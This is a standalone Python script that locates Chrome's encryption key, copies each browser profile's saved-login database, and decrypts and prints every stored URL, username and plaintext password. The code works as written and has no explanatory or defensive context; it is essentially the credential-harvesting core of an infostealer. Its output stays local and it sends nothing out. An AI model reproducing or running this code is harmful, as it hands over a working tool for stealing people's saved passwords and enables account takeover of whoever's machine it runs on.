import os
import json
import base64
import sqlite3
import win32crypt
from Cryptodome.Cipher import AES
import shutil

def get_master_key():
    local_state_path = os.path.join(os.environ["USERPROFILE"],
                                    "AppData", "Local", "Google", "Chrome",
                                    "User Data", "Local State")
    with open(local_state_path, "r", encoding="utf-8") as f:
        local_state = json.loads(f.read())

    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    key = key[5:]
    master_key = win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
    return master_key

def decrypt_password(buff, master_key):
    try:
        iv = buff[3:15]
        payload = buff[15:]
        cipher = AES.new(master_key, AES.MODE_GCM, iv)
        decrypted_pass = cipher.decrypt(payload)
        decrypted_pass = decrypted_pass[:-16].decode()
        return decrypted_pass
    except Exception:
        return "Error"

def get_chrome_passwords():
    master_key = get_master_key()
    base_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data")
    profiles = [d for d in os.listdir(base_path) if d == "Default" or d.startswith("Profile")]

    for profile in profiles:
        login_db = os.path.join(base_path, profile, "Login Data")
        if not os.path.exists(login_db):
            continue

        print(f"\n[!] Verifyng: {profile}")
        temp_db = f"temp_{profile}.db"
        
        try:
            shutil.copy2(login_db, temp_db)
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            cursor.execute("SELECT action_url, username_value, password_value FROM logins")
            rows = cursor.fetchall()
            
            for r in rows:
                url, user, encrypted_pass = r[0], r[1], r[2]
                password = ""
                
                if encrypted_pass:
                    if encrypted_pass[:3] in [b'v10', b'v11']:
                        password = decrypt_password(encrypted_pass, master_key)
                    
                    if not password or password == "decrypt error":
                        try:
                            decrypted = win32crypt.CryptUnprotectData(encrypted_pass, None, None, None, 0)[1]
                            password = decrypted.decode('utf-8', errors='ignore')
                        except:
                            password = "[cryptography protected]"

                    if user or url:
                        print(f"  > URL: {url}\n    User: {user}\n  Pass_hash: {encrypted_pass.hex()}\n Pass: {password}\n" + "-"*15)
            
            conn.close()
        except Exception as e:
            print(f"  [!] Erro no perfil {profile}: {e}")
        finally:
            if os.path.exists(temp_db):
                os.remove(temp_db)

if __name__ == '__main__':
    get_chrome_passwords()

# path Login Data
# %LOCALAPPDATA%\Google\Chrome\User Data